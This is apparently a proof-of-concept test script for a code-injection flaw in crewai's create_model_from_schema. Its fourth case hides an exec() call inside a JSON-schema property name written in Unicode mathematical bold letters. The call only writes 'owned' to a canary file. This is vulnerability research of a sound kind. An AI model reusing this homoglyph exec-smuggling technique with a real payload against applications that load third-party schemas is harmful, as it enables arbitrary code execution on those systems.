"""create_model_from_schema : nom de back-edge (ForwardRef) tiré d'un schéma tiers."""
import sys, pathlib
from importlib.metadata import version
from crewai.utilities.pydantic_schema_utils import create_model_from_schema
canary = pathlib.Path(sys.argv[1]); canary.unlink(missing_ok=True)
print("crewai", version("crewai"), "pydantic", version("pydantic"))

def rec(prop):
    # racine = $ref vers une définition qui se référence elle-même via la propriété `prop`
    return {"$ref": "#/$defs/N", "$defs": {"N": {"title": "Node", "type": "object", "properties": {
        "v": {"type": "integer"}, prop: {"type": "array", "items": {"$ref": "#/$defs/N"}}},
        "required": ["v"]}}}

def run(label, prop):
    try:
        M = create_model_from_schema(rec(prop))
        print(f"{label}: créé, complet={M.__pydantic_complete__}", end=" ; ")
        try:
            print("validate:", str(M.model_validate({"v": 1, prop: [{"v": 2, prop: []}]}).model_dump())[:90])
        except Exception as e:
            print("validate erreur:", type(e).__name__, str(e).splitlines()[0][:150])
    except Exception as e:
        print(f"{label}: exception", type(e).__name__, str(e).splitlines()[0][:150])

# 1) quickstart de la docstring
P = create_model_from_schema({"title": "Person", "type": "object",
    "properties": {"name": {"type": "string"}, "age": {"type": "integer"}}, "required": ["name"]})
print("quickstart:", P(name="John", age=30).model_dump())
# 2) schéma récursif légitime
run("récursif 'children'", "children")
# 3) cas limite légitime : nom de propriété non-identifiant (courant dans les schémas MCP)
run("récursif 'child-nodes'", "child-nodes")
# 4) propriété piégée : expression Python qui survit à str.title() (lettres mathématiques, NFKC)
code = f"open({str(canary)!r},'w').write('owned')"
B = lambda w: "".join(chr(0x1D41A + ord(c) - 97) for c in w)  # MATHEMATICAL BOLD SMALL
prop = f"{B('exec')}({B('bytes')}({list(code.encode())}).{B('decode')}())"
print("nom de propriété après .title() identique :", prop.title() == prop)
run("propriété piégée", prop)
print("canary existe :", canary.exists(), repr(canary.read_text()) if canary.exists() else "")
